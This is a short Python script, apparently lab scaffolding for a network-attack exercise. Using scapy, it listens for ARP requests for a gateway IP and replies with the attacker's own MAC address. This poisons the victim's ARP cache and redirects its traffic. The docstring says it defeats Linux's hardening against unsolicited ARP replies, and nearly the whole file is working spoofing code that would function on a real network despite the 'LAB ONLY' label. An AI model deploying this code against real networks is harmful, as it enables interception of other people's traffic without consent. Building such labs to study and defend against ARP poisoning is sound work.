#!/usr/bin/env python3
"""Answer ARP requests for the gateway IP with the attacker's MAC. LAB ONLY.

Runs in the attacker namespace alongside `attack run`, as lab scaffolding -- it
is NOT part of the attack tool. In this nested-netns lab the real gateway is a
live, co-located host, and a modern Linux victim ignores the tool's unsolicited
ARP replies for an entry it already has (anti-spoofing hardening), re-confirming
the real gateway whenever it probes. Answering the victim's ARP *requests* (which
Linux always honours) lets the poison win reliably. On a real LAN against a
passive router this is unnecessary -- there the tool's poisoning works on its own.
"""
from __future__ import annotations

import os

from scapy.all import ARP, Ether, conf, get_if_hwaddr, sendp, sniff  # type: ignore

IFACE = os.environ.get("RESP_IFACE", "lab0")
GW = os.environ.get("RESP_GW", "10.0.0.1")


def main() -> None:
    conf.verb = 0
    mac = get_if_hwaddr(IFACE)
    print(f"[arp-responder] answering who-has {GW} -> {mac} on {IFACE}", flush=True)

    def handle(pkt) -> None:
        if not pkt.haslayer(ARP) or not pkt.haslayer(Ether):
            return
        arp = pkt[ARP]
        if int(arp.op) != 1 or arp.pdst != GW:
            return  # only ARP requests for the gateway IP
        reply = Ether(dst=pkt[Ether].src, src=mac) / ARP(
            op=2, psrc=GW, hwsrc=mac, pdst=arp.psrc, hwdst=arp.hwsrc
        )
        sendp(reply, iface=IFACE, verbose=False)

    sniff(iface=IFACE, filter="arp", prn=handle, store=False)


if __name__ == "__main__":
    main()
